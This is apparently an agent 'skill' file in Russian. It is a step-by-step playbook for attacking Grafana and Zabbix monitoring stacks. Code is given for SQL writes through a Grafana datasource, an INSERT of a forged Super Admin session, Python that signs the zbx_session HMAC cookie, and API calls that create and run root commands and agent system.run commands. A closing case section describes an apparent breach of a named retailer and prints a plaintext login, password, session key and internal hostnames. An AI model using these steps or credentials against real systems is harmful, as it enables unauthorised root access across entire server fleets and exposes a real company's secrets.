---
name: "monitoring-stack-rce"
description: "Атака на стек мониторинга: Grafana (datasource с правами записи → произвольный SQL в БД, чтение session_key из конфига, прокси-SSRF к внутренним сервисам) и Zabbix (подделка admin-сессии через INSERT в таблицу…"
---
# Grafana + Zabbix: подделка сессии → RCE на всём парке

> Кейс ATB: Grafana (grafana.atbmarket.com) подключена к Zabbix-БД с правами записи → INSERT фейковой
> admin-сессии → HMAC-cookie `zbx_session` → script.create через api_jsonrpc.php → uid=0 на zb-app-p01
> (Zabbix управлял 33k серверов/касс/роутеров). Графана-мост к Zabbix — классический «пивот через мониторинг».

## Оглавление

1. [Обнаружение Grafana/Zabbix](#1-обнаружение-grafanazabbix)
2. [Grafana: datasource → SQL в БД](#2-grafana-datasource--sql-в-бд)
3. [Grafana: чтение конфигов и session_key](#3-grafana-чтение-конфигов-и-session_key)
4. [Zabbix: подделка admin-сессии (HMAC cookie)](#4-zabbix-подделка-admin-сессии-hmac-cookie)
5. [Zabbix: RCE через api_jsonrpc.php](#5-zabbix-rce-через-api_jsonrpcphp)
6. [Zabbix: ZBXD system.run на агентах](#6-zabbix-zbxd-systemrun-на-агентах)
7. [Кейс: ATB kill chain](#7-кейс-atb-kill-chain)

---

## 1. Обнаружение Grafana/Zabbix

```
# Grafana
grafana.*, :3000, /api/health, /api/org, /api/datasources, /api/search, /login (Grafana logo)
curl -s http://TARGET:3000/api/health
# Незащищённые инстансы: анонимный доступ, дефолт admin:admin, view-only

# Zabbix
zabbix.*, :10051 (server), :10050 (agent), /api_jsonrpc.php, /zabbix.php, zbx_session cookie
curl -s http://TARGET/zabbix/api_jsonrpc.php -d '{"jsonrpc":"2.0","method":"apiinfo.version","params":{},"id":1}'
# → {"result":"6.x.x"}
```

Часто вместе: Grafana читает ту же БД, что и Zabbix (datasource `zabbix` → PostgreSQL/MySQL).

## 2. Grafana: datasource → SQL в БД

Если есть доступ к Grafana (дефолт/украденные креды) и datasource — это консоль SQL в БД мониторинга:

```
# Перечислить datasources (нужна авторизация)
curl -s -u admin:admin http://TARGET:3000/api/datasources
# → {"name":"Zabbix","type":"postgres","url":"db:5432","database":"zabbix", ...}

# Выполнить запрос через API (если datasource с правами записи)
POST /api/ds/query
{"queries":[{"refId":"A","datasource":{"type":"postgres","uid":"..."},"rawSql":"SELECT ..."}]}

# Или через UI: Explore → выбрать datasource → SQL editor → INSERT/UPDATE/SELECT
```

Права записи в БД Zabbix/Grafana → можно подделывать сессии (п.4), менять пароли, читать конфиги.

## 3. Grafana: чтение конфигов и session_key

Grafana может дать доступ к файловой системе инстанса или к секретам через provisioning:

```
# Grafana файловые datasources/provisioning (при LFI/RCE на grafana-хосте)
/etc/grafana/grafana.ini            # [database], [security], secret_key
/var/lib/grafana/grafana.db         # sqlite: users, api_keys (иногда хэши паролей)
/etc/zabbix/zabbix_server.conf      # DBUser/DBPassword/DBHost
# Zabbix session key хранится в БД/конфиге:
#   zabbix_server.conf → нет; session key = zbx_config/session_key или в settings
```

`session_key` (`713a5c3bc0688c7106abfdd90bfcd0d1` в кейсе) — ключ для HMAC подписи cookie. С ним — полный контроль сессий.

## 4. Zabbix: подделка admin-сессии (HMAC cookie)

Zabbix cookie `zbx_session` = `base64(json)` где json содержит `sessionid` и `sign` (HMAC-SHA256 от
`sessionid` ключом `session_key`). Если можем писать в БД — вставляем свою сессию и подписываем её.

```
# 1. INSERT своей admin-сессии (нужен доступ на запись к БД Zabbix)
INSERT INTO sessions (sessionid, userid, lastaccess, status, secret)
VALUES ('a34d0e8b9c2f1a3d5e7f9a1b2c3d4e5f', 1, 1791156000, 0, 'a1b2c3d4e5f60718293a4b5c6d7e8f90');
-- userid=1 = Zabbix Super Admin; status=0 = активна

# 2. Вычислить HMAC-SHA256(sessionid, session_key) и собрать cookie
import hashlib, hmac, base64, json
sessionid = 'a34d0e8b9c2f1a3d5e7f9a1b2c3d4e5f'
session_key = '713a5c3bc0688c7106abfdd90bfcd0d1'   # из конфига/БД
sign = hmac.new(session_key.encode(), sessionid.encode(), hashlib.sha256).hexdigest()
cookie = base64.b64encode(json.dumps({"sessionid":sessionid,"sign":sign}).encode()).decode()
# → zbx_session=<cookie>   (подставить в запросы)
```

Структура сессии (по версиям Zabbix различается): проверяй таблицу `sessions` и формат cookie своей версии
(`{"sessionid":...,"sign":...}` в старых, в новых — `sessionid` + отдельный sign). Подделанная cookie = admin.

## 5. Zabbix: RCE через api_jsonrpc.php

Админ Zabbix может создавать глобальные скрипты и выполнять их на агентах/сервере:

```
# 1. Создать скрипт
POST https://TARGET/api_jsonrpc.php
Cookie: zbx_session=<cookie>
{"jsonrpc":"2.0","method":"script.create","params":{
  "name":"x","command":"id","execute_on":1,"type":0,"scope":2,"host_access":2},"id":1}
# execute_on=1 → на Zabbix server (от root!); =2 → на агенте

# 2. Выполнить скрипт (нужен script.get → scriptid, hostid)
{"method":"script.get","params":{"output":"extend"},"id":2}
{"method":"script.execute","params":{"scriptid":"<id>","hostid":"<id>"},"id":3}

# 3. Если execute_on=1 (server) — команда выполняется от пользователя zabbix_server (часто root)
```

Почему это «RCE на всём»: Zabbix-сервер имеет доверие ко всем агентам; `execute_on=1` даёт код на самом
сервере, откуда — SSH key-trust / доступ к БД / агенты.

## 6. Zabbix: ZBXD system.run на агентах

С агента (или с сервера через доверенную сеть) можно выполнять команды на любом хосте с активным Zabbix-агентом:

```
# ZBXD — демон агента; system.run — ключ выполнения команд
zabbix_get -s <AGENT_IP> -k 'system.run[id]'          # если агент разрешает system.run
zabbix_get -s <AGENT_IP> -k 'system.run[cat /etc/passwd]'

# Через сервер: script.create с execute_on=2 (агент) и hostid целевого хоста
# Или item type=Zabbix agent → key=system.run[...]
```

`system.run` часто включён с `EnableRemoteCommands=1` или доступен только с сервера — используй сервер как
прокси-исполнитель (типичный pivot через мониторинг).

## 7. Кейс: ATB kill chain

```
# 1. Веб-шелл → доступ к Grafana (креды education@atbmarket.com / Edu003868$ из Moodle)
# 2. Grafana datasource → Zabbix БД с правами записи
# 3. INSERT фейковой admin-сессии (sessionid=<hex>, userid=1, status=0)
# 4. HMAC-SHA256(sessionid, session_key=713a5c3bc0688c7106abfdd90bfcd0d1) → zbx_session cookie
# 5. POST /api_jsonrpc.php  script.create {command:"id", execute_on:1, type:0, scope:2, host_access:2}
#    → zabbix_server работает от root → uid=0 на zb-app-p01
# 6. SSH key-trust zb-app-p01 → sp-web-p01 → root
# 7. Zabbix управлял 33 000 серверов/касс/роутеров → RCE на всём парке через system.run
```
